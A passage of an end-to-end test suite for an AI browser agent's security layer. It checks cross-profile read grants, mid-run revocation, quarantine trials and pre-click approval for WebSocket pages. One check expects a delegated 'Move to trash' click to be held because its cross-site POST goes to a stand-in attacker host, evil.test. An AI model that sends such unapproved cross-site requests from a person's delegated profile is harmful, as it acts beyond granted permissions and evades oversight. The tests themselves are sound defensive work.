    try { g = c.aci.profiles.grants.create({ home: run.home, target: { profileId: 'p2', label: 'B', name: 'Work', home: false }, sites: [base], ops: ['read'], expiry: 'task', runId: run.id }) } catch (error) { info('isolation.grant.error', String(error && error.message)) }
    check('(b) a read grant for one origin of B', !!g, g)
    const r1 = await ext.dispatch({ tool: 'read', args: { tab: tabB.id } })
    const t1 = JSON.stringify(r1)
    check('(b) read grant: B\'s granted origin is readable and shows B\'s identity, not A\'s', r1.ok && /who=work/.test(t1) && /storage=\[work\]/.test(t1) && !/personal/.test(t1), { ok: r1.ok, code: r1.code })
    const st = stepsOf()
    const lastB = [...st].reverse().find((s) => s.tool === 'read' && s.profile && s.profile.profileId === 'p2' && s.verdict !== 'block')
    const firstA = st.find((s) => s.tool === 'read' && s.profile && s.profile.profileId === 'p1')
    info('isolation.labels', { b: lastB && { label: lastB.profile.label, name: lastB.profile.name, home: lastB.profile.home }, a: firstA && { label: firstA.profile.label, home: firstA.profile.home } })
    check('(b) acting-account label: B\'s read is labelled B / Work (not home); A\'s read is labelled A (home)', !!lastB && lastB.profile.label === 'B' && lastB.profile.name === 'Work' && lastB.profile.home === false && !!firstA && firstA.profile.label === 'A' && firstA.profile.home === true, { lastB: lastB && lastB.profile, firstA: firstA && firstA.profile })
    const snapB = await ext.dispatch({ tool: 'snapshot', args: { tab: tabB.id } })
    const details = (String((snapB.data && snapB.data.text) || '').match(/button "Show details"[^\n]*\[ref=(e\d+)\]/) || [])[1]
    const c1 = details ? await ext.dispatch({ tool: 'act', args: { tab: tabB.id, kind: 'click', ref: details } }) : { ok: false, code: 'no_ref' }
    const clickedB = await ev(tabB, `document.getElementById('ck').textContent`)
    info('isolation.readOnlyClick', { ok: c1.ok, code: c1.code })
    check('(b) read grant: a click in B is refused (interact not granted) and nothing changed on B\'s page', !c1.ok && c1.code !== 'no_ref' && !/details/.test(clickedB), { code: c1.code, clickedB })
    await withTimeout(tabB.wc.loadURL(`${otherBase}/who`), 8000, 'B other origin')
    const r2 = await ext.dispatch({ tool: 'read', args: { tab: tabB.id } })
    info('isolation.otherOrigin', { ok: r2.ok, code: r2.code })
    check('(b) read grant: another origin of B is refused', !r2.ok, { ok: r2.ok, code: r2.code })
    // (c) revoke mid-run
    await withTimeout(tabB.wc.loadURL(`${base}/who`), 8000, 'B back')
    const r3 = await ext.dispatch({ tool: 'read', args: { tab: tabB.id } })
    check('(c) before the revoke the granted origin is readable again', r3.ok, { code: r3.code })
    const tRev = now()
    if (g) c.aci.profiles.grants.revoke(g.id)
    const r4 = await ext.dispatch({ tool: 'read', args: { tab: tabB.id } })
    info('isolation.revoked', { ok: r4.ok, code: r4.code, ms: now() - tRev })
    check('(c) revoked mid-run: the very next call to B is refused at once, nothing of B returned', !r4.ok && now() - tRev < 2000 && !/who=work/.test(JSON.stringify(r4)), { code: r4.code, ms: now() - tRev })
    const r5 = await ext.dispatch({ tool: 'read', args: { tab: tabA.id } })
    check('(c) after the revoke the run still works in its own profile A', r5.ok && /who=personal/.test(JSON.stringify(r5)), { code: r5.code })
    await ext.end()
    for (const t of [tabA, tabB]) { try { t.win.destroy() } catch { /* gone */ } }
  }

  // 7. Q-SEC: DELEGATED PROFILE. A second profile ('Work', p2) with a task grant (read + interact) for this site. A click on a change-labelled control is the
  //    delegated state-change Ask (policy crossprofile.state_change), answered by a quarantine TRIAL: "Archive" (nothing leaves) is released with no question;
  //    "Move to trash" (cross-site POST) is held and asked; deny => 0 hits. Polish 2: the Work tab now lives in its OWN real session (persist:acira-p2).
  {
    const r = crypto.randomBytes(3).toString('hex')
    env.state.browserProfiles = [{ id: 'p1', name: 'P' }, { id: 'p2', name: 'Work' }]
    env.state.settings = { ...(env.state.settings || {}), defaultProfileId: 'p1' }
    const ext = await c.aci.runtime.startExternalRun({ principal: { kind: 'mcp', pairingId: 'e2e', client: 'trial-core-e2e' }, title: 'Delegated ' + r, origins: [server.base()], allowActions: true })
    const run = c.aci.runtime.runs.get(ext.runId)
    info('delegated.home', run.home && run.home.profileId)
    let granted = null
    try {
      granted = c.aci.profiles.grants.create({ home: run.home, target: { profileId: 'p2', label: 'B', name: 'Work', home: false }, sites: [server.base()], ops: ['read', 'interact'], expiry: 'task', runId: run.id })
    } catch (error) { info('delegated.grant.error', String(error && error.message)) }
    check('delegated: a task grant (read + interact) on the Work profile', !!granted, granted)
    const tab = await openTab(env, 'about:blank', 'p2')
    check('delegated: the Work tab lives in its own real session (persist:acira-p2), not the home one', tab.wc.session === env.ses2 && tab.wc.session !== env.ses, env.partitionOf('p2'))
    c.aci.runtime.tabs.claim(run, 'root', tab.id, 'owned')
    await c.aci.runtime.tabs.whenReady(run.id, 'root')
    await withTimeout(tab.wc.loadURL(`${server.base()}/xpage?r=${r}`), 8000, 'xpage load')
    const snap = await ext.dispatch({ tool: 'snapshot', args: { tab: tab.id } })
    const text = snap && snap.ok && snap.data && typeof snap.data.text === 'string' ? snap.data.text : ''
    const archive = (text.match(/button "Archive"[^\n]*\[ref=(e\d+)\]/) || [])[1]
    const trash = (text.match(/button "Move to trash"[^\n]*\[ref=(e\d+)\]/) || [])[1]
    check('delegated: both controls found on the Work tab', !!archive && !!trash, { snap: snap && snap.ok ? 'ok' : snap, text: text.slice(0, 300) })
    const caseOf = (before) => cases().filter((q) => q.run_id === run.id && !before.includes(q.id))
    if (archive) {
      const before = cases().map((q) => q.id)
      const p = ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: archive } })
      const first = await Promise.race([p.then(() => 'result'), waitFor(() => pending(c, run.id).length > 0, 15000).then((x) => (x ? 'card' : 'timeout'))])
      if (first === 'card') { info('delegated.archive.card', pending(c, run.id)[0]); c.aci.runtime.answerApproval({ id: pending(c, run.id)[0].id, choice: 'deny', via: 'panel' }) }
      const res = await withTimeout(p, 30000, 'archive click')
      const st = await ev(tab, `document.getElementById('state').textContent`).catch((e) => 'err:' + e.message)
      const qs = caseOf(before)
      info('delegated.archive', { first, ok: res.ok, delivery: res.delivery, code: res.code, cases: qs.map((q) => ({ triggers: q.triggers, rules: q.rule_ids, verdict: q.verdict, profile: q.profile_id, trial: !!q.trial })) })
      check('delegated Archive: ran as a quarantine trial on the Work tab (cross_profile case, trial facts)', qs.some((q) => q.profile_id === 'p2' && (q.triggers || []).includes('cross_profile') && !!q.trial), qs.map((q) => ({ t: q.triggers, trial: !!q.trial, p: q.profile_id })))
      check('delegated Archive: nothing left -> released with NO question (A7), done, DOM changed', first === 'result' && res.delivery === 'done' && st === 'archived' && qs.some((q) => (q.rule_ids || []).includes('A7')), { first, delivery: res.delivery, st, rules: qs.map((q) => q.rule_ids) })
    }
    if (trash) {
      const n = `xtrash-${r}`
      const before = cases().map((q) => q.id)
      const p = ext.dispatch({ tool: 'act', args: { tab: tab.id, kind: 'click', ref: trash } })
      const gotCard = await waitFor(() => pending(c, run.id).length > 0, 15000)
      const settledEarly = await Promise.race([p.then((x) => x), sleep(5).then(() => null)])
      check('delegated Move to trash (cross-site POST): held and asked (or blocked), never auto-allowed', gotCard || (settledEarly && settledEarly.code === 'quarantine_blocked'), settledEarly)
      check('delegated Move to trash: 0 hits while held', server.hits(n) === 0, server.hits(n))
      if (gotCard) {
        const req = pending(c, run.id)[0]
        info('delegated.trash.card', { whyTpl: req.whyTpl, ruleIds: req.ruleIds, trial: req.trial || null })
        check('delegated Move to trash: the card is the trial card listing the held cross-site POST', !!(req.trial && req.trial.heldEffects && req.trial.heldEffects.some((e) => /evil\.test/.test(e.host) && e.method === 'POST')), req.trial)
        c.aci.runtime.answerApproval({ id: req.id, choice: 'deny', via: 'panel' })
      }
      const res = await withTimeout(p, 30000, 'trash click')
      await sleep(1500)
      const qs = caseOf(before)
      info('delegated.trash', { ok: res.ok, delivery: res.delivery, code: res.code, cases: qs.map((q) => ({ triggers: q.triggers, rules: q.rule_ids, verdict: q.verdict, trial: !!q.trial })) })
      check('delegated Move to trash: ran as a trial (the click happened under the hold)', qs.some((q) => (q.triggers || []).includes('cross_profile') && !!q.trial), qs.map((q) => ({ t: q.triggers, trial: !!q.trial })))
      check('delegated Move to trash deny: not_sent and 0 hits 1.5 s later', res.delivery === 'not_sent' && server.hits(n) === 0, { delivery: res.delivery, code: res.code, hits: server.hits(n) })
    }

    // 8. Q-SEC2 (board #1): the same delegated run on a Work page that sends its change over a WebSocket it opened on load (WhatsApp Web style). The trial
    //    cannot hold socket frames, so "nothing held" is no evidence: the click must be asked BEFORE it happens (no trial, the page untouched, 0 frames);
    //    deny = not_sent and still 0 frames. (Block 7 above is the control: an HTTP-only page keeps the trial and its no-question A7.)
    {
      // the person's own Work chat, already open with its socket live BEFORE the agent claims the tab (the realistic case: the claim-time census finds it)
      const tab2 = await openTab(env, 'about:blank', 'p2')
      await withTimeout(tab2.wc.loadURL(`${server.base()}/wspage?r=${r}`), 8000, 'wspage load')
      const open = await waitFor(async () => (await ev(tab2, `document.getElementById('state').textContent`).catch(() => '')) === 'ws-open', 8000)
      check('ws: the Work page opened its WebSocket (server saw the handshake)', open && server.entries.some((e) => e.method === 'WS' && e.n === `ws-${r}:open`), { open })
      c.aci.runtime.tabs.claim(run, 'root', tab2.id, 'owned')
      await c.aci.runtime.tabs.whenReady(run.id, 'root')
      try { await withTimeout(env.trial.channelsReady(tab2.id), 8000, 'channel census') } catch { /* reported below */ }
      const census = (() => { try { return env.trial && typeof env.trial.channels === 'function' ? env.trial.channels(tab2.id) : null } catch (e) { return { error: String(e && e.message) } } })()
      info('ws.census', census && { summary: census.summary, state: census.state, sockets: census.sockets })
      check('ws: the claim-time census found the live same-site socket (not "unknown")', !!census && census.summary === 'same_site' && census.state === 'resolved', census && { summary: census.summary, state: census.state })
      const snap2 = await ext.dispatch({ tool: 'snapshot', args: { tab: tab2.id } })
      const text2 = snap2 && snap2.ok && snap2.data && typeof snap2.data.text === 'string' ? snap2.data.text : ''
      const block = (text2.match(/button "Block"[^\n]*\[ref=(e\d+)\]/) || [])[1]
      check('ws: the Block control found on the Work chat tab', !!block, text2.slice(0, 200))
      if (block) {
        const before = cases().map((q) => q.id)
        const trialsBefore = trialsOf().length
        const p = ext.dispatch({ tool: 'act', args: { tab: tab2.id, kind: 'click', ref: block } })
        const first = await Promise.race([p.then(() => 'result'), waitFor(() => pending(c, run.id).length > 0, 15000).then((x) => (x ? 'card' : 'timeout'))])
        const stBefore = await ev(tab2, `document.getElementById('state').textContent`).catch((e) => 'err:' + e.message)
        check('ws Block: asked BEFORE the click (a card, no result first)', first === 'card', first)
        check('ws Block: nothing happened on the page while asked (no click, 0 socket frames)', stBefore === 'ws-open' && server.wsFrames(`ws-${r}`) === 0, { stBefore, frames: server.wsFrames(`ws-${r}`) })
        if (first === 'card') {
          const req = pending(c, run.id)[0]
          info('ws.block.card', { whyTpl: req.whyTpl, ruleIds: req.ruleIds, trial: req.trial || null })
          check('ws Block: the card is the pre-click delegated question (no trial, nothing held)', !req.trial && (req.ruleIds || []).includes('crossprofile.state_change'), { ruleIds: req.ruleIds, trial: req.trial || null })
          c.aci.runtime.answerApproval({ id: req.id, choice: 'deny', via: 'panel' })
        }
        const res = await withTimeout(p, 30000, 'ws block click')
        await sleep(1000)
        const stAfter = await ev(tab2, `document.getElementById('state').textContent`).catch((e) => 'err:' + e.message)
        const qs = caseOf(before)
        info('ws.block', { ok: res.ok, delivery: res.delivery, code: res.code, trialsAdded: trialsOf().length - trialsBefore, cases: qs.map((q) => ({ triggers: q.triggers, rules: q.rule_ids, verdict: q.verdict, trial: !!q.trial })) })
        check('ws Block deny: not_sent, never clicked, 0 socket frames 1 s later, no trial ran', res.delivery === 'not_sent' && stAfter === 'ws-open' && server.wsFrames(`ws-${r}`) === 0 && !qs.some((q) => !!q.trial), { delivery: res.delivery, code: res.code, stAfter, frames: server.wsFrames(`ws-${r}`) })
      }
    }

    // 9. Q-SEC2 (lead follow-up): a page the agent opens ITSELF (the tab is claimed first, then the page loads) must still connect its own same-site
    //    WebSocket: the always-on sentinel watches it, but a same-site socket of the page's own site is ordinary traffic (Slack, WhatsApp Web, Notion ...).
    //    (a) in the delegated Work profile on the run that already ran trials; (b) at home on a fresh run with no trial at all.
    const claimThenLoad = async (runObj, profileId, tag) => {
      const rr = `${tag}-${crypto.randomBytes(2).toString('hex')}`
      const t = await openTab(env, 'about:blank', profileId)
      c.aci.runtime.tabs.claim(runObj, 'root', t.id, 'owned')
      await c.aci.runtime.tabs.whenReady(runObj.id, 'root')
      await withTimeout(t.wc.loadURL(`${server.base()}/wspage?r=${rr}`), 8000, 'wspage load')
      const open = await waitFor(async () => (await ev(t, `document.getElementById('state').textContent`).catch(() => '')) === 'ws-open', 6000)
      const evs = (env.trial.sentinel && env.trial.sentinel.events ? env.trial.sentinel.events() : []).filter((e) => String(e.url || '').includes(`ws-${rr}`)).map((e) => ({ kind: e.kind, reason: e.reason, why: e.why }))
      const handshake = server.entries.some((e) => e.method === 'WS' && e.n === `ws-${rr}:open`)
      return { open, handshake, evs, tab: t }
    }
    {
      const a = await claimThenLoad(run, 'p2', 'claimed-p2')
      info('ws.claimedFirst.p2', { open: a.open, handshake: a.handshake, sentinel: a.evs, trialStats: env.trial.stats && { lateCancelled: env.trial.stats.lateCancelled } })
      check('ws: a page loaded INTO an agent-claimed Work tab connects its own same-site WebSocket', a.open && a.handshake, { open: a.open, handshake: a.handshake, sentinel: a.evs })
      const ext2 = await c.aci.runtime.startExternalRun({ principal: { kind: 'mcp', pairingId: 'e2e-ws', client: 'trial-core-e2e' }, title: 'Home ws ' + r, origins: [server.base()], allowActions: true })
      const run2 = c.aci.runtime.runs.get(ext2.runId)
      const b = await claimThenLoad(run2, 'p1', 'claimed-home')
      info('ws.claimedFirst.home', { open: b.open, handshake: b.handshake, sentinel: b.evs })
      check('ws: a page loaded INTO an agent-claimed home tab (fresh run, no trial) connects its own same-site WebSocket', b.open && b.handshake, { open: b.open, handshake: b.handshake, sentinel: b.evs })
      await ext2.end()
    }
    await ext.end()
  }

  info('trialsSeen', trialsOf().length)
  const failed = results.filter((x) => !x.ok)
  console.log('TRIAL_CORE_E2E_RESULT ' + JSON.stringify({ passed: results.length - failed.length, failed: failed.length, results, infos }))
  try { await c.aci.dispose() } catch { /* ignore */ }
  try { c.store.close && c.store.close() } catch { /* ignore */ }
  for (const t of [...env.tabs.values()]) { try { t.win.destroy() } catch { /* gone */ } }
  try { env.anchor.destroy() } catch { /* gone */ }
  server.close()
  other.close()
  app.exit(failed.length ? 1 : 0)
}

main().catch((error) => {
  console.log('TRIAL_CORE_E2E_RESULT ' + JSON.stringify({ passed: 0, failed: 1, fatal: String(error && error.stack || error).slice(0, 1500), results }))
  app.exit(1)
})
setTimeout(() => { console.log('TRIAL_CORE_E2E_RESULT ' + JSON.stringify({ fatal: 'global timeout', results })); app.exit(1) }, 240_000).unref()
